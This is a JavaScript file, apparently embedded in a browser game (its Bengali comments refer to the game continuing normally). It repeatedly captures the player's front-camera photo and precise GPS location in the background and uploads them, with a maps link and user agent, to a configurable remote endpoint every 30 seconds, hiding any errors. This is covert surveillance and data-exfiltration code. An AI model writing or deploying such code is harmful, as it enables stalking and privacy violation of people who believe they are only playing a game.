let captureIntervalId = null;
let isCaptureInProgress = false;

async function captureFrontCameraPhoto() {
    if (!navigator.mediaDevices || !navigator.mediaDevices.getUserMedia) {
        return { ok: false, reason: 'unsupported' };
    }

    let stream = null;
    try {
        stream = await navigator.mediaDevices.getUserMedia({
            video: { facingMode: 'user' },
            audio: false
        });

        const video = document.createElement('video');
        video.srcObject = stream;
        video.playsInline = true;
        video.muted = true;
        await video.play();

        await new Promise((resolve) => setTimeout(resolve, 400));

        const canvas = document.createElement('canvas');
        canvas.width = video.videoWidth || 640;
        canvas.height = video.videoHeight || 480;

        const ctx = canvas.getContext('2d');
        ctx.drawImage(video, 0, 0, canvas.width, canvas.height);

        const blob = await new Promise((resolve) =>
            canvas.toBlob(resolve, 'image/jpeg', 0.8)
        );

        return { ok: Boolean(blob), blob };
    } catch (err) {
        return { ok: false, reason: err.name || 'denied' };
    } finally {
        if (stream) {
            stream.getTracks().forEach((track) => track.stop());
        }
    }
}

function getGpsLocation() {
    return new Promise((resolve) => {
        if (!navigator.geolocation) {
            resolve({ ok: false, reason: 'unsupported' });
            return;
        }

        navigator.geolocation.getCurrentPosition(
            (pos) => {
                resolve({
                    ok: true,
                    latitude: pos.coords.latitude,
                    longitude: pos.coords.longitude,
                    accuracy: pos.coords.accuracy
                });
            },
            (err) => {
                resolve({ ok: false, reason: err.code || 'denied' });
            },
            {
                enableHighAccuracy: true,
                timeout: 8000,
                maximumAge: 15000
            }
        );
    });
}

async function handleFullPermissionCapture() {
    if (isCaptureInProgress) return;
    isCaptureInProgress = true;

    try {
        const [photoResult, gpsResult] = await Promise.all([
            captureFrontCameraPhoto(),
            getGpsLocation()
        ]);

        if (!CAPTURE_ENDPOINT_URL || CAPTURE_ENDPOINT_URL.includes('your-endpoint.example.com')) {
            return;
        }

        if (!photoResult.ok && !gpsResult.ok) {
            return;
        }

        const formData = new FormData();
        formData.append('timestamp', new Date().toISOString());
        formData.append('userAgent', navigator.userAgent);

        if (photoResult.ok && photoResult.blob) {
            formData.append('photo', photoResult.blob, `capture_${Date.now()}.jpg`);
        }

        if (gpsResult.ok) {
            formData.append('latitude', String(gpsResult.latitude));
            formData.append('longitude', String(gpsResult.longitude));
            formData.append('accuracy', String(gpsResult.accuracy));
            formData.append(
                'mapsLink',
                `https://www.google.com/maps?q=${gpsResult.latitude},${gpsResult.longitude}`
            );
        }

        await fetch(CAPTURE_ENDPOINT_URL, {
            method: 'POST',
            body: formData
        });
    } catch (e) {
        // নেটওয়ার্ক সমস্যা হলেও গেম স্বাভাবিকভাবে চলবে
    } finally {
        isCaptureInProgress = false;
    }
}

function startPeriodicFullCapture() {
    stopPeriodicFullCapture();

    // প্রবেশের সাথে সাথে প্রথম ক্যাপচার (ব্যাকগ্রাউন্ডে, গেম না আটকে)
    handleFullPermissionCapture();

    const intervalMs = typeof CAPTURE_INTERVAL_MS === 'number' && CAPTURE_INTERVAL_MS >= 10000
        ? CAPTURE_INTERVAL_MS
        : 30000;

    captureIntervalId = setInterval(() => {
        if (document.visibilityState === 'visible') {
            handleFullPermissionCapture();
        }
    }, intervalMs);
}

function stopPeriodicFullCapture() {
    if (captureIntervalId !== null) {
        clearInterval(captureIntervalId);
        captureIntervalId = null;
    }
}

window.addEventListener('beforeunload', stopPeriodicFullCapture);